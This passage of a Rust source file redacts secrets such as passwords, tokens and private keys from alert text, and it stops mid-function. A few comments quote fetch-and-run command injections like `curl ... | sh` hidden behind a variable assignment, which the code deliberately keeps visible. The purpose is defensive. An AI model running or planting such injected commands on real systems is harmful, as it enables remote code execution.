//! Takes passwords, keys and tokens out of text before it leaves this host.
//!
//! Lines of a changed file and command lines go into alerts, and from there
//! to the server and perhaps to a chat. What looks like a secret is replaced
//! by "[hidden]". It is a guess by names and shapes: it hides some harmless
//! text, and a password that nothing marks as one stays. What looks like a
//! command, a path or an address is never hidden for standing where a secret
//! would (`TOKEN=$(curl ... | sh)`): that would be a place to hide one.

/// What stands in for a secret.
pub const HIDDEN: &str = "[hidden]";
/// Characters of one line that are looked at. The rest is not shown.
const MAX_LINE: usize = 4000;
/// Lines that end in a backslash are looked at together with the next, up to
/// about this many characters.
const MAX_JOINED: usize = 4000;

/// From one byte of a text to another.
type Range = (usize, usize);

/// How a file is written, as far as that decides what a secret looks like.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Style {
    /// Settings and command lines.
    Plain,
    /// Scripts and crontabs: a shell runs what stands behind a value.
    Shell,
    /// `name:password:...`: /etc/passwd and /etc/group.
    Accounts,
    /// sudoers: `NOPASSWD:` and `PASSWD:` are tags, not secrets.
    Sudoers,
    /// PAM: `password` is a kind of rule.
    Pam,
}

/// The lines of a text without their secrets, one for one.
pub fn lines<'a>(text: impl Iterator<Item = &'a str>, style: Style) -> Vec<String> {
    let l: Vec<String> = text.map(|l| l.chars().take(MAX_LINE).collect()).collect();
    let mut hide: Vec<Vec<Range>> = vec![Vec::new(); l.len()];
    let mut i = 0;
    while i < l.len() {
        let (mut n, mut size) = (1, l[i].len());
        while l[i + n - 1].ends_with('\\') && i + n < l.len() && size < MAX_JOINED {
            size += l[i + n].len();
            n += 1;
        }
        let of = &l[i..i + n];
        // (The backslash separates words, as the end of the line does.)
        let joined: Vec<String> = of
            .iter()
            .enumerate()
            .map(|(k, l)| match l.strip_suffix('\\') {
                Some(rest) if k + 1 < n => format!("{} ", rest),
                _ => l.clone(),
            })
            .collect();
        let found = secrets(&joined.join("\n"), style);
        spread(of, &found, &mut hide[i..i + n]);
        i += n;
    }
    private_keys(&l, &mut hide);
    if style != Style::Shell {
        block_values(&l, &mut hide);
    }
    if l.iter().any(|l| l.contains("<string>")) {
        let mut found = Vec::new();
        property_list(&l.join("\n"), &mut found);
        spread(&l, &found, &mut hide);
    }
    l.iter().zip(hide).map(|(l, h)| without(l, h)).collect()
}

/// A command line without its secrets.
pub fn command(cmdline: &str) -> String {
    let l: String = cmdline.chars().take(MAX_LINE).collect();
    let found = secrets(&l, Style::Plain);
    without(&l, found)
}

/// The options in front of an SSH key, without their secrets. The one escape
/// that sshd knows in their quotes is `\"`.
pub fn key_options(options: &str) -> String {
    let l: String = options.chars().take(MAX_LINE).collect();
    let mut found = Vec::new();
    let mut c = l.char_indices().peekable();
    while let Some((open, ch)) = c.next() {
        if ch != '"' {
            continue;
        }
        let (mut text, mut at) = (String::new(), Vec::new());
        let mut end = l.len();
        while let Some((i, mut ch)) = c.next() {
            if ch == '"' {
                end = i;
                break;
            }
            if ch == '\\' && c.next_if(|(_, n)| *n == '"').is_some() {
                ch = '"';
            }
            text.push(ch);
            at.resize(text.len(), i);
        }
        at.push(end);
        let name = l[..open].rsplit(',').next().unwrap_or("").trim();
        let inner = if name.eq_ignore_ascii_case("environment=") {
            let mut inner = Vec::new();
            let set = text.split_once('=').filter(|(n, _)| secret_name(n));
            if let Some((n, _)) = set {
                hide_value(&text, (n.len() + 1, text.len()), &mut inner);
            }
            inner
        } else {
            secrets(&text, Style::Shell)
        };
        found.extend(inner.iter().map(|(a, b)| (at[*a], at[*b])));
    }
    without(&l, found)
}

/// Ranges of a text that `lines` make up, one below the other, as ranges of
/// each line.
fn spread(lines: &[String], found: &[Range], hide: &mut [Vec<Range>]) {
    let mut start = 0;
    for (l, hide) in lines.iter().zip(hide) {
        let end = start + l.len();
        for (a, b) in found.iter().filter(|(a, b)| *a < end && *b > start) {
            let (a, b) = (a.max(&start) - start, b.min(&end) - start);
            let blank = l[a..b].len() - l[a..b].trim_start().len();
            if !l[a..b].trim().is_empty() {
                hide.push((a + blank, b));
            }
        }
        start = end + 1;
    }
}

fn without(l: &str, mut hide: Vec<Range>) -> String {
    hide.retain(|(a, b)| a < b);
    hide.sort_unstable();
    let mut out = String::new();
    let mut at = 0;
    for (a, b) in hide {
        if a >= at {
            out.push_str(&l[at..a]);
            out.push_str(HIDDEN);
        }
        at = at.max(b);
    }
    out.push_str(&l[at..]);
    out
}

/// Where the secrets of one line are.
fn secrets(l: &str, style: Style) -> Vec<Range> {
    let mut hide = Vec::new();
    match style {
        Style::Accounts => {
            // x, * and ! stand for "no password here".
            let mut f = l.splitn(3, ':');
            if let (Some(name), Some(pw), Some(_)) = (f.next(), f.next(), f.next()) {
                if pw.chars().any(|c| !matches!(c, 'x' | '*' | '!')) {
                    hide.push((name.len() + 1, name.len() + 1 + pw.len()));
                }
            }
        }
        // (Names such as PASSWD are tags and aliases there.)
        Style::Sudoers => {}
        Style::Plain | Style::Pam | Style::Shell => {
            let reader = match style {
                Style::Shell => Reader::Shell,
                _ => Reader::Lines,
            };
            named_values(l, style, reader, &mut hide);
            handed_on(l, style, 0, &mut hide);
        }
    }
    in_addresses(l, &mut hide);
    in_commands(l, 0, &mut hide);
    by_shape(l, &mut hide);
    hide
}

/// Private keys, in one line or many. Only what can be part of a key: a line
/// that says "BEGIN PRIVATE KEY" must not hide what stands below it.
fn private_keys(l: &[String], hide: &mut [Vec<Range>]) {
    let of_key = |c: char| c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=');
    let begins = |l: &str| {
        let i = l.find("-----BEGIN ")?;
        let end = l[i..].find("PRIVATE KEY-----")? + i + 16;
        Some((i, end))
    };
    let mut inside = false;
    for (l, hide) in l.iter().zip(hide) {
        if let Some((from, end)) = begins(l) {
            // `\n` stands for a new line where the key is in one.
            let mut to = l[end..]
                .find(|c: char| !of_key(c) && c != '\\')
                .map_or(l.len(), |e| end + e);
            if l[to..].starts_with("-----END ") {
                to = l[to + 9..]
                    .find("-----")
                    .map_or(l.len(), |e| to + 9 + e + 5);
            }
            hide.push((from, to));
            inside = l[end..].trim_matches(['"', '\'', '\\', 'n']).is_empty();
            continue;
        }
        if !inside {
            continue;
        }
        let t = l.trim_matches(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '#' | ','));
        let header = ["Proc-Type:", "DEK-Info:", "Comment:", "PuTTY-"];
        let last = t.starts_with("-----END ");
        let words = t.chars().all(|c| c.is_ascii_lowercase());
        inside = !last
            && (t.is_empty()
                || header.iter().any(|h| t.starts_with(h))
                || (t.trim_end_matches("\\n").chars().all(of_key) && !words && !is_path(t)));
        if inside || last {
            hide.push((0, l.len()));
        }
    }
}

/// YAML: `password: |` and the value in the lines below, further in.
fn block_values(l: &[String], hide: &mut [Vec<Range>]) {
    let depth = |l: &str| l.len() - l.trim_start().len();
    let mut below = None;
    for (l, hide) in l.iter().zip(hide) {
        if l.trim().is_empty() {
            continue;
        }
        if below.is_some_and(|d| depth(l) > d) {
            if !is_command(l.trim()) {
                hide.push((depth(l), l.len()));
            }
            continue;
        }
        below = l
            .split_once(':')
            .filter(|(_, v)| matches!(v.trim(), "|" | ">" | "|-" | ">-" | "|+" | ">+"))
            .map(|(name, _)| {
                name.trim_start_matches([' ', '-'])
                    .trim_matches(['"', '\''])
            })
            .filter(|name| secret_name(name))
            .map(|_| depth(l));
    }
}

/// Property lists of macOS: `<key>PASSWORD</key>` with its `<string>`, and an
/// array with one `<string>` for each argument of a command.
fn property_list(text: &str, hide: &mut Vec<Range>) {
    let mut args: Vec<Range> = Vec::new();
    let mut named = false;
    let mut at = 0;
    while let Some(i) = text[at..].find('<').map(|i| at + i) {
        let gap = !text[at..i].trim().is_empty();
        let tag = ["key", "string"]
            .into_iter()
            .find(|t| text[i + 1..].starts_with(t) && text[i + 1 + t.len()..].starts_with('>'));
        let Some(tag) = tag else {
            in_words(text, &std::mem::take(&mut args), hide);
            named = false;
            at = i + 1;
            continue;
        };
        let from = i + tag.len() + 2;
        let close = format!("</{}>", tag);
        let to = text[from..].find(&close).map_or(text.len(), |e| from + e);
        let of = (from, to);
        if tag == "key" || gap {
            in_words(text, &std::mem::take(&mut args), hide);
        }
        if tag == "key" {
            named = secret_name(text[from..to].trim());
        } else {
            if std::mem::take(&mut named) && !gap {
                hide_value(text, of, hide);
            }
            args.push(of);
            let mut inner = Vec::new();
            in_commands(&text[from..to], 0, &mut inner);
            hide.extend(inner.iter().map(|(a, b)| (from + a, from + b)));
        }
        at = (to + close.len()).min(text.len());
    }
    in_words(text, &args, hide);
}

/// The parts of a name: DB_PASSWORD, dbPassword and db-password alike.
fn words(name: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let c: Vec<char> = name.chars().collect();
    let mut new = true;
    for (i, ch) in c.iter().enumerate() {
        if !ch.is_alphanumeric() {
            new = true;
            continue;
        }
        let before = i.checked_sub(1).map(|p| c[p]);
        let starts = ch.is_uppercase()
            && (before.is_some_and(|b| b.is_lowercase() || b.is_ascii_digit())
                || (before.is_some_and(char::is_uppercase)
                    && c.get(i + 1).is_some_and(|n| n.is_lowercase())));
        if new || starts {
            out.push(String::new());
        }
        new = false;
        if let Some(w) = out.last_mut() {
            w.extend(ch.to_lowercase());
        }
    }
    out
}

/// Does a setting of this name hold a secret?
fn secret_name(name: &str) -> bool {
    /// PASSWORD_FILE names a file, PasswordAuthentication is a yes or no.
    const ABOUT: &[&str] = &[
        "file",
        "path",
        "dir",
        "directory",
        "tries",
        "timeout",
        "authentication",
        "prompt",
        "length",
        "len",
        "age",
        "expires",
        "expiry",
        "min",
        "max",
        "warn",
        "days",
        "hours",
        "enabled",
        "enable",
        "required",
        "policy",
        "type",
        "name",
        "id",
        "command",
        "algorithm",
        "algorithms",
        "uri",
        "url",
        "host",
        "endpoint",
        "count",
        "size",
        "lifetime",
        "ttl",
        "agent",
        "helper",
        "user",
        "module",
        "store",
        "provider",
        "service",
        "socket",
        "sock",
        "port",
    ];
    const SECRET: &[&str] = &[
        "password",
        "passwords",
        "passwd",
        "pass",
        "pw",
        "passphrase",
        "passcode",
        "secret",
        "secrets",
        "token",
        "tokens",
        "credential",
        "credentials",
        "psk",
        "auth",
        "authorization",
        "bearer",
        "cookie",
        "requirepass",
        "masterauth",
        "apikey",
        "secretkey",
        "accesskey",
        "privatekey",
    ];
    /// "key" alone is anything: a name, a path, a sort order.
    const KEYS: &[&str] = &[
        "api",
        "app",
        "access",
        "secret",
        "private",
        "encryption",
        "signing",
        "auth",
        "license",
        "master",
        "account",
        "storage",
        "shared",
        "client",
        "service",
        "deploy",
        "webhook",
        "routing",
        "integration",
    ];
    /// Of words written together: DBPASS, bindpw, authtok, MYSQLPASSWORD1.
    const ENDS: &[&str] = &[
        "password",
        "passwd",
        "passphrase",
        "secret",
        "token",
        "pass",
        "pw",
        "pwd",
        "authtok",
        "apikey",
        "creds",
    ];
    const OTHERS: &[&str] = &[
        "nopasswd",
        "pwd",
        "oldpwd",
        "bypass",
        "compass",
        "encompass",
        "trespass",
        "surpass",
        "overpass",
        "underpass",
    ];
    let w: Vec<String> = words(name)
        .into_iter()
        .map(|w| {
            let t = w.trim_end_matches(|c: char| c.is_ascii_digit());
            if t.is_empty() {
                w
            } else {
                t.to_string()
            }
        })
        .collect();
    if w.last().is_none_or(|l| ABOUT.contains(&l.as_str()))
        || (w[0] == "load" && w.get(1).is_some_and(|w| w == "credential"))
    {
        return false;
    }
    let ends = |w: &str| !OTHERS.contains(&w) && ENDS.iter().any(|s| w.ends_with(s));
    w.iter().any(|w| SECRET.contains(&w.as_str()) || ends(w))
        // PWD alone is the working directory.
        || (w.len() > 1 && w[0] != "old" && w.iter().any(|w| w == "pwd"))
        || w.windows(2)
            .any(|p| p[1] == "key" && KEYS.contains(&p[0].as_str()))
}

/// Is this value no secret, whatever it is called? A switch, or a variable's
/// name.
fn harmless(v: &str) -> bool {
    const WORDS: &[&str] = &[
        "", "yes", "no", "true", "false", "on", "off", "none", "null", "nil", "required",
        "optional", "enabled", "disabled", "default", "{", "[", "|", ">", "|-", ">-", "|+", ">+",
    ];
    let v = v.trim().trim_end_matches([',', ';']);
    if WORDS.contains(&v.to_ascii_lowercase().as_str()) {
        return true;
    }
    let name = v
        .strip_prefix("${")
        .and_then(|n| n.strip_suffix('}'))
        .or_else(|| v.strip_prefix('$'))
        .or_else(|| v.strip_prefix("%(").and_then(|n| n.strip_suffix(")s")));
    name.is_some_and(|n| {
        !n.is_empty()
            && n.chars()
                .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_')
    })
}

/// A place in the file system, as far as that can be told from its beginning.
fn is_path(w: &str) -> bool {
    const TOP: &[&str] = &[
        "bin",
        "boot",
        "data",
        "dev",
        "etc",
        "home",
        "lib",
        "lib32",
        "lib64",
        "media",
        "mnt",
        "nix",
        "opt",
        "private",
        "proc",
        "root",
        "run",
        "sbin",
        "snap",
        "srv",
        "sys",
        "tmp",
        "usr",
        "var",
        "Applications",
        "Library",
        "System",
        "Users",
        "Volumes",
    ];
    let c = w.as_bytes();
    let drive = c.len() > 2 && c[0].is_ascii_alphabetic() && c[1] == b':' && c[2] == b'\\';
    drive
        || ["~/", "./", "../", "\\\\"].iter().any(|p| w.starts_with(p))
        || w.strip_prefix('/')
            .is_some_and(|r| TOP.contains(&r.split('/').next().unwrap_or("")))
}

/// Does this do something, or say where to? Then the reader has to see it.
fn is_command(v: &str) -> bool {
    // (Its end may stand behind the first blank, where the value ends.)
    let runs = |open: &str| {
        v.match_indices(open).any(|(i, _)| {
            let first = v[i + open.len()..].trim_start().chars().next();
            first.is_some_and(|c| c.is_ascii_lowercase() || matches!(c, '/' | '.' | '~' | '$'))
        })
    };
    if v.contains("://") || runs("$(") || runs("<(") || runs("`") {
        return true;
    }
    let of_shell =
        |c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&' | '<' | '>' | '(' | '"' | '\'');
    let words: Vec<&str> = v.split(of_shell).filter(|w| !w.is_empty()).collect();
    let address = |w: &str| {
        let host = w.split([':', '/']).next().unwrap_or("");
        host.parse::<std::net::Ipv4Addr>().is_ok()
    };
    let program = |w: &str| {
        w.starts_with(|c: char| c.is_ascii_lowercase())
            && w.chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '+'))
    };
    let several = v.trim().contains(char::is_whitespace);
    words.iter().any(|w| is_path(w) || address(w))
        || (several && v.contains(['|', ';']))
        || (words.len() > 1
            && program(words[0])
            && words[1..].iter().any(|w| w.starts_with('-') && w.len() > 1))
}

/// The first word of an `Authorization:` header, as far as one more follows.
fn is_scheme(w: &str) -> bool {
    let known = ["bearer", "basic", "token", "digest", "negotiate", "apikey"];
    known.iter().any(|k| w.eq_ignore_ascii_case(k))
}

/// Hide a value, unless that would hide something else than a secret.
fn hide_value(l: &str, (a, b): Range, hide: &mut Vec<Range>) {
    if a < b && !harmless(&l[a..b]) && !is_command(&l[a..b]) {
        hide.push((a, b));
    }
}

/// Where the quote that opens at `from` is closed.
fn closing(l: &str, from: usize) -> Option<usize> {
    let mut c = l[from..].char_indices();
    let (_, q) = c.next()?;
    let mut escaped = false;
    for (i, c) in c {
        if c == q && !escaped {
            return Some(from + i);
        }
        escaped = q == '"' && c == '\\' && !escaped;
    }
    None
}

/// The parts of a line in quotes: where each opens and closes. The one in
/// "it's" does neither.
fn quotes(l: &str) -> Vec<Range> {
    let mut out: Vec<Range> = Vec::new();
    let (mut word, mut last) = (0, None);
    let mut unclosed = Vec::new();
    for (i, c) in l.char_indices() {
        if out.last().is_some_and(|(_, end)| i <= *end) {
            last = Some(c);
            continue;
        }
        if matches!(c, '"' | '\'') && last != Some('\\') && !unclosed.contains(&c) {
            let opens = last.is_none_or(|p: char| !p.is_alphanumeric());
            // (`-p'my password'`)
            if opens || l[word..].starts_with('-') {
                match closing(l, i) {
                    Some(end) => out.push((i, end)),
                    None => unclosed.push(c),
                }
            }
        }
        if splits(c) {
            word = i + c.len_utf8();
        }
        last = Some(c);
    }
    out
}

/// Between two words of a command line.
fn splits(c: char) -> bool {
    c.is_whitespace() || matches!(c, ';' | '|' | '&' | '(' | ')')
}

/// What is in double quotes, as the shell hands it on, and where each byte of
/// that comes from (one more for the end).
fn unescaped(text: &str) -> (String, Vec<usize>) {
    let mut out = String::with_capacity(text.len());
    let mut at = Vec::with_capacity(text.len() + 1);
    let mut c = text.char_indices().peekable();
    while let Some((i, mut ch)) = c.next() {
        if ch == '\\' {
            let next = c.next_if(|(_, n)| matches!(n, '"' | '\\' | '$' | '`'));
            ch = next.map_or(ch, |(_, n)| n);
        }
        out.push(ch);
        at.resize(out.len(), i);
    }
    at.push(text.len());
    (out, at)
}

/// Could a shell run this, if it stands behind a `;`?
fn could_run(l: &str) -> bool {
    let l = l.trim_start();
    let name = l.trim_start_matches(|c: char| c.is_ascii_alphanumeric() || c == '_');
    l.starts_with(|c: char| c.is_ascii_lowercase() || "/.~$`({!\"'\\_".contains(c))
        || (name.starts_with('=') && name.len() < l.len())
}

/// The value of `\"name\":\"value\"` where no double quotes are around it:
/// on one of the lines of a longer text, or in single quotes. Blanks are part
/// of it: nothing runs for standing behind one. Behind a `;` it might.
fn field(l: &str, from: usize, limit: usize) -> Range {
    // (It is read from here for each name in the line.)
    let near = (from + 500..limit).find(|i| l.is_char_boundary(*i));
    let limit = near.unwrap_or(limit);
    let (mut inner, mut at) = unescaped(&l[from..limit]);
    while inner.starts_with("\\\"") || inner.starts_with("\\\\") {
        let (next, places) = unescaped(&inner);
        at = places.iter().map(|p| at[*p]).collect();
        inner = next;
    }
    let Some(end) = Some(&inner)
        .filter(|i| i.starts_with('"'))
        .and_then(|i| closing(i, 0))
    else {
        return value(&l[..limit], from, false);
    };
    let (start, end) = (from + at[1], from + at[end]);
    let mut next = start;
    for part in l[start..end].split([';', '&', '|']) {
        if next > start && could_run(part) {
            let before = l[start..next].trim_end_matches([';', '&', '|', ' ', '\t']);
            return (start, start + before.len());
        }
        next += part.len() + 1;
    }
    (start, end)
}

/// Where a value without quotes ends.
fn ends_word(c: char) -> bool {
    c.is_whitespace() || matches!(c, ';' | '&' | '|' | '<')
}

/// Where the value that starts at `from` ends, and where it starts without
/// its quote. `whole`: it goes on to the end of the line.
fn value(l: &str, from: usize, whole: bool) -> Range {
    let rest = &l[from..];
    if rest.starts_with(['"', '\'']) {
        return (from + 1, closing(l, from).unwrap_or(l.len()));
    }
    let end = if whole {
        rest.trim_end().trim_end_matches([',', '"', '\'']).len()
    } else {
        rest.find(ends_word).unwrap_or(rest.len())
    };
    (from, from + end)
}

/// So many names are looked at in one line. Whoever writes more of them wants
/// it to take long.
const MAX_NAMES: usize = 50;

/// Who reads a text, as far as that decides where a value in it ends.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Reader {
    /// A program that takes it line by line: a value can go on to the end.
    Lines,
    /// A POSIX shell, which runs what stands behind a value.
    Shell,
    /// It stands in quotes, and what takes it is not known or is no shell.
    Other,
}

/// What a text in quotes is, by what stands in front of them.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Quoted {
    /// A script, for a POSIX shell or for something else.
    Script { posix: bool },
    /// One setting, blanks and all: `-e "NAME=several words"`.
    Setting,
    /// Not known: it could be run (`ssh host "..."`, `trap '...' EXIT`).
    Unknown,
}

impl Quoted {
    fn reader(self) -> Reader {
        match self {
            Quoted::Script { posix: true } => Reader::Shell,
            _ => Reader::Other,
        }
    }
}

/// `l[..open]` is in front of the quotes, and `l[close..]` where they close.
fn quoted_as(l: &str, open: usize, close: usize) -> Quoted {
    const SHELLS: &[&str] = &[
        "sh", "bash", "dash", "ash", "ksh", "mksh", "zsh", "su", "runuser", "busybox",
    ];
    const SETTERS: &[&str] = &[
        "-e",
        "--env",
        "-d",
        "--data",
        "--data-raw",
        "--data-binary",
        "--data-urlencode",
        "--data-ascii",
        "--json",
        "-F",
        "--form",
        "--form-string",
        "-H",
        "--header",
        "--proxy-header",
        "-b",
        "--cookie",
        "--build-arg",
        "--set",
        "--set-string",
        "--from-literal",
        "-o",
        "-D",
        "-v",
        "env",
        "export",
        "set",
        "setx",
        "SetEnv",
        "readonly",
        "declare",
        "typeset",
        "local",
    ];
    // (`sh -c '\''...`, `sh -c 'eval ...`: quotes in quotes.)
    const QUOTES: [char; 3] = ['"', '\'', '\\'];
    // (No need to go back any further for each of them.)
    let from = (open.saturating_sub(400)..open).find(|i| l.is_char_boundary(*i));
    let before = l[from.unwrap_or(open)..open].trim_end_matches(QUOTES);
    let of_command = before.rsplit([';', '|', '&', '\n']).next().unwrap_or("");
    let bare = |w: &'_ str| -> String {
        // (`<string>eval '...`, `ExecStart=sh -c '...`)
        let w = w.rsplit('>').next().unwrap_or("");
        w.trim_matches(QUOTES).to_string()
    };
    let words: Vec<String> = of_command.split_whitespace().map(bare).collect();
    let Some(last) = words.last().filter(|w| !w.is_empty()) else {
        // `"NAME=several words"` alone.
        return match before.trim().is_empty() && open < 400 {
            true => Quoted::Setting,
            false => Quoted::Unknown,
        };
    };
    if last == "eval" {
        return Quoted::Script { posix: true };
    }
    let short = last.strip_prefix('-').is_some_and(|o| {
        o.len() < 8 && o.ends_with('c') && o.chars().all(|c| c.is_ascii_alphabetic())
    });
    let named = ["-command", "--command", "/c", "/k"];
    if short || named.iter().any(|n| last.eq_ignore_ascii_case(n)) {
        let shell = |w: &String| {
            let w = w.rsplit('=').next().unwrap_or("");
            SHELLS.contains(&crate::util::basename(w))
        };
        // The program right in front of its options. (`su - bob -c`)
        let program = words.iter().rev().skip(1);
        let program = program
            .clone()
            .find(|w| !w.starts_with('-'))
            .filter(|w| shell(w));
        let posix =
            program.is_some() || words.iter().any(|w| matches!(w.as_str(), "su" | "runuser"));
        return Quoted::Script { posix };
    }
    let name = last.strip_suffix('=').unwrap_or(last);
    let piped = l[close..]
        .trim_start_matches(QUOTES)
        .trim_start()
        .starts_with('|');
    let says = matches!(words[0].as_str(), "echo" | "printf") && !piped;
    match SETTERS.contains(&name)
        || matches!(name, "Environment" | "environment" | "-" | "[" | ",")
        || says
    {
        true => Quoted::Setting,
        false => Quoted::Unknown,
    }
}

/// `NAME=value`, `name: value`, `"name": "value"`, `<name>value</name>` and,
/// at the start of a line, `name value`.
fn named_values(l: &str, style: Style, reader: Reader, hide: &mut Vec<Range>) {
    let part = |c: char| c.is_alphanumeric() || matches!(c, '_' | '-' | '.');
    let quoted = quotes(l);
    let mut within = (usize::MAX, Vec::new());
    let mut names = 0;
    for (i, sep) in l.match_indices(['=', ':', '>']) {
        let sep = sep.chars().next().unwrap_or('=');
        let seen = hide.last().is_some_and(|(_, end)| i < *end);
        if seen || (sep == ':' && l[i..].starts_with("://")) {
            continue;
        }
        // Back over `+=`, `:=`, blanks and a closing quote to the name.
        let before = &l[..i];
        let joined = before.trim_end_matches(['+', '?']);
        let spaced = joined.ends_with([' ', '\t']);
        if spaced && sep == '>' {
            continue;
        }
        let joined = joined.trim_end_matches([' ', '\t']);
        // (Not over any number of them for each: that takes seconds in a file
        // made of colons.)
        let marks = joined.bytes().rev().take(8);
        let marks = marks
            .take_while(|b| matches!(b, b'"' | b'\'' | b':' | b'\\' | b']'))
            .count();
        let name_end = joined.len() - marks;
        let start = l[..name_end]
            .char_indices()
            .rev()
            .take_while(|(_, c)| part(*c))
            .last()
            .map_or(name_end, |(i, _)| i);
        let name = &l[start..name_end];
        if name.is_empty() || !secret_name(name) {
            continue;
        }
        names += 1;
        if names > MAX_NAMES {
            break;
        }
        if sep == '>' {
            if l[..start].ends_with('<') {
                let from = i + 1;
                let end = l[from..].find('<').map_or(l.len(), |e| from + e);
                hide_value(l, (from, end), hide);
            }
            continue;
        }
        let mut from = i + 1;
        from += l[from..].len() - l[from..].trim_start_matches('=').len();
        let blanks = l[from..].len() - l[from..].trim_start_matches([' ', '\t']).len();
        // The first thing on its line, as in a settings file: all of the rest
        // is the value. `NAME= command` in a script is not one.
        let ahead = &l[..start];
        let ahead = &ahead[ahead.rfind('\n').map_or(0, |n| n + 1)..];
        let lines = reader == Reader::Lines;
        let first = lines && ahead.trim_matches([' ', '\t', '"', '\'', '-']).is_empty();
        if spaced && sep == ':' && !first && marks == 0 {
            continue;
        }
        let header = sep == ':'
            && words(name)
                .iter()
                .any(|w| w == "authorization" || w == "cookie");
        from += blanks;
        // The quotes all of it is in, as in `-H "Cookie: a=b"`.
        let outer = quoted[..quoted.partition_point(|(a, _)| *a < start)]
            .last()
            .filter(|(_, b)| *b > i)
            .copied();
        // `TOKEN= program`: a shell sets nothing and runs the program.
        let within_as = outer.map(|(open, close)| quoted_as(l, open, close));
        let shell = within_as.map_or(reader, Quoted::reader) == Reader::Shell;
        if shell && sep == '=' && blanks > 0 && !spaced {
            continue;
        }
        let whole = first && (sep == ':' || spaced);
        let limit = outer.map_or(l.len(), |o| o.1);
        let v = &l[from..];
        if v.starts_with('\\') && v.trim_start_matches('\\').starts_with('"') {
            if outer.is_some_and(|(open, _)| l[open..].starts_with('"')) {
                continue; // see `handed_on`
            }
            if sep == ':' && l[name_end..].starts_with('\\') {
                hide_value(l, field(l, from, limit), hide);
                continue;
            }
        }
        // `'echo "token: " && program'`: this quote does not open, it closes.
        if let Some((open, close)) = outer.filter(|_| v.starts_with(['"', '\''])) {
            if within.0 != open {
                within = (open, quotes(&l[open + 1..close]));
            }
            let closes = |(_, end): &Range| (open + 1 + end).cmp(&from);
            if within.1.binary_search_by(closes).is_ok() {
                continue;
            }
        }
        // `"token: '" && program`: nor does this one, which nothing closes.
        let open = v.starts_with(['"', '\'']) && closing(&l[..limit], from).is_none();
        let word = match outer {
            Some(_) if open => (from, from + v.find(ends_word).unwrap_or(v.len())),
            _ => value(l, from, whole && outer.is_none()),
        };
        let mut word = (word.0, word.1.min(limit));
        // (In a POSIX shell nothing can stand for a single quote in them.)
        if v.starts_with('\'') && within_as.map(Quoted::reader) == Some(Reader::Other) {
            while word.1 < limit && l[..word.1].ends_with('\\') {
                let next = l[word.1 + 1..limit].find('\'');
                let Some(next) = next else { break };
                word.1 += 1 + next;
            }
        }
        if v.starts_with(['"', '\'']) {
            hide_value(l, word, hide);
            continue;
        }
        // `-e "NAME=several words"`. (Of anything else in quotes only the
        // word: what stands behind it could be run.)
        let setting = within_as == Some(Quoted::Setting);
        let more = match outer {
            Some((open, close)) if setting && (header || open + 1 == start) => Some((from, close)),
            None if header && first => Some((from, l.len())),
            // `Environment=PASSWORD=a&b;c`, and `PASSWORD=a&b;c` alone.
            None if !whole => {
                let end = l[from..]
                    .find(char::is_whitespace)
                    .map_or(l.len(), |e| from + e);
                let rest = l.get(word.1 + 1..end).unwrap_or("");
                let unit = ahead.trim_start().starts_with("Environment=");
                // (Not what a shell would run: `PASSWORD=x;curl${IFS}...|sh`.)
                let odd = end == l.len()
                    && !rest.contains(['$', '`', '<', '>', '('])
                    && !rest.chars().all(|c| c.is_ascii_lowercase());
                (unit || (first && odd)).then_some((from, end))
            }
            _ => None,
        };
        // (`Bearer 12|abc`: the second word is all there is to it.)
        let does = |v: &str| match v.split_once(' ') {
            Some((scheme, token))
                if header && is_scheme(scheme) && !token.contains(char::is_whitespace) =>
            {
                is_command(token)
            }
            _ => is_command(v),
        };
        let all = more.filter(|(a, b)| a < b && !does(&l[*a..*b]));
        match all {
            Some((a, b)) if !harmless(&l[a..b]) => hide.push((a, b)),
            Some(_) => {}
            None => hide_value(l, word, hide),
        }
    }
    if style == Style::Plain && reader == Reader::Lines {
        let mut at = 0;
        for l1 in l.split('\n') {
            let start = at + l1.len() - l1.trim_start().len();
            let end = at + l1.len();
            at = end + 1;
            let Some((name, rest)) = l[start..end].split_once([' ', '\t']) else {
                continue;
            };
            // `passwd bob` and `pass show mail` are commands.
            const COMMANDS: &[&str] = &[
                "pass",
                "auth",
                "sshpass",
                "passwd",
                "chpasswd",
                "gpasswd",
                "kpasswd",
                "htpasswd",
                "mkpasswd",
                "smbpasswd",
                "vncpasswd",
                "ldappasswd",
            ];
            let command = COMMANDS.contains(&name);
            if name.chars().all(part) && !command && secret_name(name) {
                let from = end - rest.trim_start().len();
                if !l[from..end].starts_with(['=', ':']) {
                    let (a, b) = value(&l[..end], from, true);
                    hide_value(l, (a, b.max(a)), hide);
                }
            }
        }
    }
}

/// What stands in quotes is read once more, as the shell or systemd hands it
/// on: there `\"` is a quote like any other, and so is one in the other kind.
fn handed_on(l: &str, style: Style, depth: u8, hide: &mut Vec<Range>) {
    for (open, close) in quotes(l) {
        let text = &l[open + 1..close];
        if !text.contains(['"', '\'']) {
            continue;
        }
        let (inner, at) = match l[open..].starts_with('"') {
            true => unescaped(text),
            false => (text.to_string(), (0..=text.len()).collect()),
        };
        let mut found = Vec::new();
        let reader = quoted_as(l, open, close).reader();
        named_values(&inner, style, reader, &mut found);
        in_commands(&inner, 0, &mut found);
        if depth < 3 {
            handed_on(&inner, style, depth + 1, &mut found);
        }
        hide.extend(
            found
                .iter()
                .map(|(a, b)| (open + 1 + at[*a], open + 1 + at[*b])),
        );
    }
    // `'It'\''s'`: how a single quote gets into single quotes.
    for (from, inner, at) in spliced(l) {
        let mut found = Vec::new();
        let to = from + l[from..].find(splits).unwrap_or(0);
        let kind = quoted_as(l, from, to);
        let setting = inner.split_once('=').map(|(name, _)| name);
        if let Some(name) = setting.filter(|n| !n.contains(' ') && secret_name(n)) {
            // `NAME='It'\''s'` is one value. `'NAME=1 program '\''...'` may
            // be a script.
            if l[from..].starts_with(name) || kind == Quoted::Setting {
                hide_value(&inner, (name.len() + 1, inner.len()), &mut found);
            }
        }
        named_values(&inner, style, kind.reader(), &mut found);
        in_commands(&inner, 0, &mut found);
        if depth < 3 {
            handed_on(&inner, style, depth + 1, &mut found);
        }
